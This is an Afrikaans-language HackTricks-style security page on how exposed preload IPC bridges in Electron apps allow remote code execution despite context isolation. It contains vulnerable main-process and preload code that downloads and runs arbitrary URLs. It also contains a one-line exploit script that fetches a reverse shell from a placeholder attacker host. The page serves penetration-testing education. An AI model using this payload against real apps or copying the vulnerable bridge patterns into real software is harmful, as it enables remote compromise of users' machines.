# Electron contextIsolation RCE via IPC

{{#include ../../banners/hacktricks-training.md}}

Context isolation maak nie ’n onveilige preload bridge veilig nie. As ’n preload privileged IPC aan renderer-inhoud blootstel, kan ’n XSS of gekompromitteerde renderer daardie bridge aanroep; RCE hang dan af van die validasie en vermoëns van die ooreenstemmende main-process handler. Electron beveel aan dat een beperkte metode per bewerking blootgestel word, IPC-senders gevalideer word en raw IPC-primitiewe nooit blootgestel word nie.<sup>[[3]](#references)[[4]](#references)</sup>

**Die meeste van hierdie voorbeelde kom hiervandaan** [**https://www.youtube.com/watch?v=xILfQGkLXQo**](https://www.youtube.com/watch?v=xILfQGkLXQo). Kyk na die video vir meer inligting.<sup>[[1]](#references)</sup>

## Voorbeeld 0

Voorbeeld van [https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21) (die volledige voorbeeld van hoe MS Teams XSS misbruik het om RCE te kry, is in daardie skyfies; hierdie is net ’n baie basiese voorbeeld):<sup>[[2]](#references)</sup>

<figure><img src="../../images/image (9) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

## Voorbeeld 1

Kyk hoe `main.js` na `getUpdate` luister en **enige URL sal aflaai en uitvoer** wat deurgegee word.\
Kyk ook hoe `preload.js` **enige IPC**-gebeurtenis vanaf main blootstel.

```javascript
// Part of code of main.js
ipcMain.on("getUpdate", (event, url) => {
  console.log("getUpdate: " + url)
  mainWindow.webContents.downloadURL(url)
  mainWindow.download_url = url
})

mainWindow.webContents.session.on(
  "will-download",
  (event, item, webContents) => {
    console.log("downloads path=" + app.getPath("downloads"))
    console.log("mainWindow.download_url=" + mainWindow.download_url)
    url_parts = mainWindow.download_url.split("/")
    filename = url_parts[url_parts.length - 1]
    mainWindow.downloadPath = app.getPath("downloads") + "/" + filename
    console.log("downloadPath=" + mainWindow.downloadPath)
    // Set the save path, making Electron not to prompt a save dialog.
    item.setSavePath(mainWindow.downloadPath)

    item.on("updated", (event, state) => {
      if (state === "interrupted") {
        console.log("Download is interrupted but can be resumed")
      } else if (state === "progressing") {
        if (item.isPaused()) console.log("Download is paused")
        else console.log(`Received bytes: ${item.getReceivedBytes()}`)
      }
    })

    item.once("done", (event, state) => {
      if (state === "completed") {
        console.log("Download successful, running update")
        fs.chmodSync(mainWindow.downloadPath, 0755)
        var child = require("child_process").execFile
        child(mainWindow.downloadPath, function (err, data) {
          if (err) {
            console.error(err)
            return
          }
          console.log(data.toString())
        })
      } else console.log(`Download failed: ${state}`)
    })
  }
)
```

```javascript
// Part of code of preload.js
window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```

Exploit:

```html
<script>
  electronSend("getUpdate", "https://attacker.com/path/to/revshell.sh")
</script>
```

## Voorbeeld 2

As die preload `shell.openExternal` blootstel sonder skemavalidering en bestemmingvalidering, kan renderer-beheerde invoer geregistreerde eksterne hanteerders begin. Of dit tot kode-uitvoering lei, hang af van die platform, geïnstalleerde hanteerders, skema en Electron-weergawe; beperk dit tot ’n eksplisiete allowlist van verwagte `https:`-bestemmings.<sup>[[3]](#references)</sup>

```javascript
// Part of preload.js code
window.electronOpenInBrowser = (url) => {
  shell.openExternal(url)
}
```

## Voorbeeld 3

As die preload onbeperkte kommunikasie met die hoofproses blootstel, kan ’n XSS arbitrêre kanaalname en data stuur. Die impak hang af van die geregistreerde IPC-hanteerders en hul magtigingskontroles.

```javascript
window.electronListen = (event, cb) => {
  ipcRenderer.on(event, cb)
}

window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```


## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Hacking van moderne rekenaartoepassings met XSS en RCE-werkswinkel](https://www.youtube.com/watch?v=xILfQGkLXQo)
- [2] [Hoe ek Microsoft Teams gehack het en $150,000 by Pwn2Own gewen het](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own)
- [3] [Electron — Sekuriteitskontrolelys](https://www.electronjs.org/docs/latest/tutorial/security)
- [4] [Electron — Konteksisolasie en veilige API-blootstelling](https://www.electronjs.org/docs/latest/tutorial/context-isolation)

{{#include ../../banners/hacktricks-training.md}}
